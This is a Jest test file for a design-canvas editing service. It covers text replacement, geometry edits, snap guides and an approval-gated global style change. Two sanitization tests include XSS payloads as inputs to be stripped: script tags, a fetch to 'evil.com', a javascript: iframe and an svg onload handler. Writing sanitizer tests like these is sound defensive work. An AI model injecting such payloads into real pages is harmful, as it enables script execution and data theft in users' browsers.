import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { DesignDirectEditService } from '../../../../src/domain/surface/design/DesignDirectEditService.js';
import { CanvasSessionService } from '../../../../src/domain/sessions/application/CanvasSessionService.js';
import { DesignSelectionBridge } from '../../../../src/domain/surface/design/DesignSelectionBridge.js';
import { ZavorthMutationPlaneService } from '../../../../src/domain/security/infrastructure/mutation/ZavorthMutationPlaneService.js';
import type { CanvasPreviewServer } from '../../../../src/domain/surface/application/CanvasPreviewServer.js';
import type { GlassBoxTraceService } from '../../../../src/domain/observability/application/GlassBoxTraceService.js';

type AnyAsPartial = {
  <T>(input: unknown): T;
};
const asPartial = ((input: unknown) => input) as AnyAsPartial;

function createTestContext(tempDir: string) {
  const broadcastPatchMock = jest.fn();
  const broadcastTokensMock = jest.fn();

  const previewServer = {
    registerSession: jest.fn(async (session: { sessionId: string }) => `http://127.0.0.1:4040/canvas/${session.sessionId}`),
    getAttemptUrl: jest.fn((sessionId: string, attemptId: string) => `http://127.0.0.1:4040/canvas/${sessionId}/attempts/${attemptId}`),
    getPreviewUrl: jest.fn((sessionId: string, attemptId: string) => `http://127.0.0.1:4040/canvas/${sessionId}/attempts/${attemptId}`),
    getVariantUrl: jest.fn((sessionId: string, variantId: string) => `http://127.0.0.1:4040/canvas/${sessionId}/variant/${variantId}`),
    broadcastPatch: broadcastPatchMock,
    broadcastTokens: broadcastTokensMock,
  };

  const traceService = {
    append: jest.fn(),
  };

  const sessionService = new CanvasSessionService(
    asPartial<CanvasPreviewServer>(previewServer),
    asPartial<GlassBoxTraceService>(traceService),
    { storageDir: path.join(tempDir, 'sessions'), enablePersistence: true },
  );

  const selectionBridge = new DesignSelectionBridge();

  const mutationPlane = new ZavorthMutationPlaneService({
    plansDir: path.join(tempDir, 'mutation-plans'),
  });

  const directEditService = new DesignDirectEditService({
    sessionService,
    previewServer: asPartial<CanvasPreviewServer>(previewServer),
    selectionBridge,
    mutationPlane,
  });

  return {
    sessionService,
    previewServer,
    selectionBridge,
    mutationPlane,
    directEditService,
    broadcastPatchMock,
  };
}

describe('DesignDirectEditService (Wave 5 - P7 Text & P8 Geometry / Global Apply)', () => {
  let tempDir: string;

  beforeEach(() => {
    tempDir = fs.mkdtempSync(path.join(os.tmpdir(), 'zavorth-direct-edit-'));
  });

  afterEach(() => {
    fs.rmSync(tempDir, { recursive: true, force: true });
  });

  it('P7: performs surgical text replacement with plain-text sanitization at zero token cost', async () => {
    const { sessionService, directEditService, broadcastPatchMock } = createTestContext(tempDir);

    const initialHtml = `<!doctype html>
<html>
  <head>
    <title>Zavorth Test App</title>
  </head>
  <body>
    <header>
      <h1 data-zv-id="hero-heading">Welcome to the Platform</h1>
      <p id="hero-subtitle">Fast, secure and governed agents.</p>
    </header>
  </body>
</html>`;

    const session = await sessionService.create({
      summary: 'Initial attempt',
      files: [{ path: 'index.html', content: initialHtml }],
    });

    const maliciousInput = '<script>alert("xss")</script> Next Generation Intelligence <style>body{display:none}</style>';
    const result = await directEditService.editText({
      sessionId: session.sessionId,
      targetAnchor: 'hero-heading',
      newText: maliciousInput,
      author: 'designer_user',
    });

    expect(result.round).toBe(2);
    expect(result.usage.totalTokens).toBe(0);
    expect(result.usage.estimatedCostUsd).toBe(0.0);
    expect(result.textEdit.sanitized).toBe(true);
    expect(result.textEdit.newText).toBe('Next Generation Intelligence');

    const updatedSession = await sessionService.getOrCreate(session.sessionId);
    const latestAttempt = updatedSession!.attempts[updatedSession!.attempts.length - 1]!;
    const updatedHtml = latestAttempt.files.find((f) => f.path === 'index.html')!.content;

    expect(updatedHtml).toContain('<h1 data-zv-id="hero-heading">Next Generation Intelligence</h1>');
    expect(updatedHtml).not.toContain('<script>');
    expect(updatedHtml).not.toContain('<style>');

    expect(broadcastPatchMock).toHaveBeenCalledWith(session.sessionId, expect.objectContaining({
      type: 'text-update',
      stableId: 'hero-heading',
      newText: 'Next Generation Intelligence',
      round: 2,
    }));
  });

  it('P8: applies geometry deltas in-frame and commits permanently with zero tokens', async () => {
    const { sessionService, directEditService, broadcastPatchMock } = createTestContext(tempDir);

    const initialHtml = `<!doctype html>
<html>
  <head><title>Geometry Test</title></head>
  <body>
    <button data-zv-id="action-btn" class="btn">Click me</button>
  </body>
</html>`;

    const session = await sessionService.create({
      summary: 'Initial attempt',
      files: [{ path: 'index.html', content: initialHtml }],
    });

    // 1. Live in-frame geometry adjustment (no commit)
    const liveResult = await directEditService.applyGeometry({
      sessionId: session.sessionId,
      targetAnchor: 'action-btn',
      delta: { width: 240, height: 56, x: 12, y: 8 },
      commit: false,
    });

    expect(liveResult.normalizedStyles.width).toBe('240px');
    expect(liveResult.normalizedStyles.height).toBe('56px');
    expect(liveResult.normalizedStyles.transform).toBe('translate(12px, 8px)');
    expect(liveResult.committedAttemptId).toBeNull();
    expect(broadcastPatchMock).toHaveBeenCalledTimes(1);

    // 2. Commit geometry permanently to HTML
    const commitResult = await directEditService.applyGeometry({
      sessionId: session.sessionId,
      targetAnchor: 'action-btn',
      delta: { width: 280, height: 64, margin: 'var(--zv-spacing-lg)' },
      commit: true,
      summary: 'Expanded CTA button bounds',
    });

    expect(commitResult.committedAttemptId).toBeDefined();
    expect(commitResult.round).toBe(2);
    expect(commitResult.usage.totalTokens).toBe(0);

    const updatedSession = await sessionService.getOrCreate(session.sessionId);
    const latestAttempt = updatedSession!.attempts[updatedSession!.attempts.length - 1]!;
    const updatedHtml = latestAttempt.files[0]!.content;

    expect(updatedHtml).toContain('width: 280px');
    expect(updatedHtml).toContain('height: 64px');
    expect(updatedHtml).toContain('margin: var(--zv-spacing-lg)');
  });

  it('P8: accurately computes alignment snap guides against sibling bounds', () => {
    const { directEditService } = createTestContext(tempDir);

    const targetRect = { x: 102, y: 50, width: 200, height: 40 };
    const siblingRects = [
      { x: 100, y: 150, width: 200, height: 60 }, // Left edge ~2px away (snap candidate)
      { x: 500, y: 52, width: 120, height: 40 },  // Top edge ~2px away (snap candidate)
      { x: 800, y: 900, width: 50, height: 50 },  // Far away (not a candidate)
    ];

    const guides = directEditService.computeAlignGuides({
      targetRect,
      siblingRects,
      snapThreshold: 5,
    });

    expect(guides.length).toBeGreaterThanOrEqual(2);

    const leftSnap = guides.find((g) => g.label === 'Align Left');
    expect(leftSnap).toBeDefined();
    expect(leftSnap!.position).toBe(100);
    expect(leftSnap!.snapDistance).toBe(2);

    const topSnap = guides.find((g) => g.label === 'Align Top');
    expect(topSnap).toBeDefined();
    expect(topSnap!.position).toBe(52);
    expect(topSnap!.snapDistance).toBe(2);
  });

  it('P8: executes governed global apply across elements with mutation plan and zero tokens', async () => {
    const { sessionService, directEditService } = createTestContext(tempDir);

    const initialHtml = `<!doctype html>
<html>
  <head>
    <style>
      :root {
        --zv-primary: #3b82f6;
      }
    </style>
  </head>
  <body>
    <button class="px-4 py-2 bg-blue-500 rounded-sm">Submit</button>
    <button class="px-4 py-2 bg-blue-500 rounded-sm">Cancel</button>
    <a href="#" class="px-4 py-2 bg-blue-500 rounded-sm">Explore</a>
  </body>
</html>`;

    const session = await sessionService.create({
      summary: 'Initial attempt',
      files: [{ path: 'index.html', content: initialHtml }],
    });

    const globalResult = await directEditService.applyGlobal({
      sessionId: session.sessionId,
      tokenKey: '--zv-primary',
      tokenValue: '#10b981',
      classTransform: {
        remove: ['bg-blue-500', 'rounded-sm'],
        add: ['bg-emerald-500', 'rounded-xl'],
      },
      requireApproval: true,
      userApproved: true,
      summary: 'Migrate button styling from blue/sharp to emerald/rounded',
    });

    expect(globalResult.round).toBe(2);
    expect(globalResult.isApproved).toBe(true);
    expect(globalResult.matchedElementsCount).toBeGreaterThan(0);
    expect(globalResult.mutationPlanId).toBeDefined();
    expect(globalResult.usage.totalTokens).toBe(0);

    const updatedSession = await sessionService.getOrCreate(session.sessionId);
    const latestAttempt = updatedSession!.attempts[updatedSession!.attempts.length - 1]!;
    const updatedHtml = latestAttempt.files[0]!.content;

    expect(updatedHtml).toContain('--zv-primary: #10b981;');
    expect(updatedHtml).toContain('class="px-4 py-2 bg-emerald-500 rounded-xl"');
    expect(updatedHtml).not.toContain('bg-blue-500');
    expect(updatedHtml).not.toContain('rounded-sm');
  });

  it('P8: holds global apply in pending state when requireApproval is true without approval', async () => {
    const { sessionService, directEditService } = createTestContext(tempDir);

    const initialHtml = `<!doctype html>
<html><body><button class="bg-blue-500">Submit</button></body></html>`;

    const session = await sessionService.create({
      summary: 'Initial attempt',
      files: [{ path: 'index.html', content: initialHtml }],
    });

    const pendingResult = await directEditService.applyGlobal({
      sessionId: session.sessionId,
      classTransform: { remove: ['bg-blue-500'], add: ['bg-emerald-500'] },
      requireApproval: true,
      userApproved: false,
    });

    expect(pendingResult.isApproved).toBe(false);
    expect(pendingResult.round).toBe(1);
    expect(pendingResult.newAttemptId).toBe(session.activeAttemptId);
    expect(pendingResult.mutationPlanId).toBeDefined();

    const sessionAfter = await sessionService.getOrCreate(session.sessionId);
    expect(sessionAfter?.attempts.length).toBe(1);
  });

  it('Phase 3 Directive 1: strictly sanitizes malicious scripts, frames, objects and control characters', () => {
    const { directEditService } = createTestContext(tempDir);

    const attackVector = '<script>fetch("http://evil.com")</script><iframe src="javascript:alert(1)"></iframe><object data="evil.swf"></object><svg onload=alert(2)>Hello \x00\x07World <style>body{color:red}</style>';
    const sanitized = directEditService.sanitizePlainText(attackVector);

    expect(sanitized).toBe('Hello World');
    expect(sanitized).not.toContain('<script>');
    expect(sanitized).not.toContain('<iframe>');
    expect(sanitized).not.toContain('<object>');
    expect(sanitized).not.toContain('<svg');
    expect(sanitized).not.toContain('<style>');
    expect(sanitized).not.toContain('javascript:');
    expect(sanitized).not.toContain('alert');
  });

  it('Phase 3 Directive 2: client script embeds requestAnimationFrame throttling on handle drag', () => {
    const script = DesignSelectionBridge.getClientScript({ sessionId: 'sess-raf-test', round: 1 });

    expect(script).toContain('requestAnimationFrame');
    expect(script).toContain('cancelAnimationFrame');
    expect(script).toContain('setupHandleDrag');
    expect(script).toContain('zavorth:design:patch-geometry');
    expect(script).toContain('sanitizePlainText');
    expect(script).toContain('paste');
  });

  it('Phase 3 Directive 3: preserves existing Tailwind utility classes when injecting inline box-model styles', async () => {
    const { sessionService, directEditService } = createTestContext(tempDir);

    const initialHtml = `<!doctype html>
<html>
  <body>
    <button data-zv-id="cta-tailwind" class="px-6 py-3 bg-indigo-600 hover:bg-indigo-700 text-white font-semibold rounded-2xl shadow-lg flex items-center gap-2">
      Launch Console
    </button>
  </body>
</html>`;

    const session = await sessionService.create({
      summary: 'Initial attempt with Tailwind classes',
      files: [{ path: 'index.html', content: initialHtml }],
    });

    const result = await directEditService.applyGeometry({
      sessionId: session.sessionId,
      targetAnchor: 'cta-tailwind',
      delta: { width: 320, height: 60, padding: '16px 24px', margin: '12px auto' },
      commit: true,
      summary: 'Adjusted CTA button dimensions and spacing',
    });

    expect(result.committedAttemptId).toBeDefined();

    const updatedSession = await sessionService.getOrCreate(session.sessionId);
    const updatedHtml = updatedSession!.attempts[updatedSession!.attempts.length - 1]!.files[0]!.content;

    // 1. Tailwind classes MUST remain 100% intact
    expect(updatedHtml).toContain('class="px-6 py-3 bg-indigo-600 hover:bg-indigo-700 text-white font-semibold rounded-2xl shadow-lg flex items-center gap-2"');

    // 2. Style attribute must be merged cleanly without breaking class or tag
    expect(updatedHtml).toContain('width: 320px');
    expect(updatedHtml).toContain('height: 60px');
    expect(updatedHtml).toContain('padding: 16px 24px');
    expect(updatedHtml).toContain('margin: 12px auto');
  });

  it('Phase 3 Directive 4: surgically updates text in nested nodes without corrupting or stripping child elements', async () => {
    const { sessionService, directEditService } = createTestContext(tempDir);

    const initialHtml = `<!doctype html>
<html>
  <body>
    <p data-zv-id="nested-lead" class="text-base text-slate-300">
      Built for <strong class="font-bold text-emerald-400">enterprise-grade</strong> autonomous security across all channels.
    </p>
  </body>
</html>`;

    const session = await sessionService.create({
      summary: 'Initial attempt with nested elements',
      files: [{ path: 'index.html', content: initialHtml }],
    });

    // Edit text targeting the trailing phrase while keeping <strong> intact
    const result = await directEditService.editText({
      sessionId: session.sessionId,
      targetAnchor: 'nested-lead',
      previousText: 'autonomous security across all channels.',
      newText: 'AI agent operations and unified execution.',
      author: 'lead_designer',
    });

    expect(result.round).toBe(2);

    const updatedSession = await sessionService.getOrCreate(session.sessionId);
    const updatedHtml = updatedSession!.attempts[updatedSession!.attempts.length - 1]!.files[0]!.content;

    // The child <strong> tag and its class must be completely preserved!
    expect(updatedHtml).toContain('<strong class="font-bold text-emerald-400">enterprise-grade</strong>');

    // The parent <p> tag and its class must be completely preserved!
    expect(updatedHtml).toContain('<p data-zv-id="nested-lead" class="text-base text-slate-300">');

    // The updated text must be present
    expect(updatedHtml).toContain('AI agent operations and unified execution.');

    // The previous text must be replaced
    expect(updatedHtml).not.toContain('autonomous security across all channels.');
  });
});

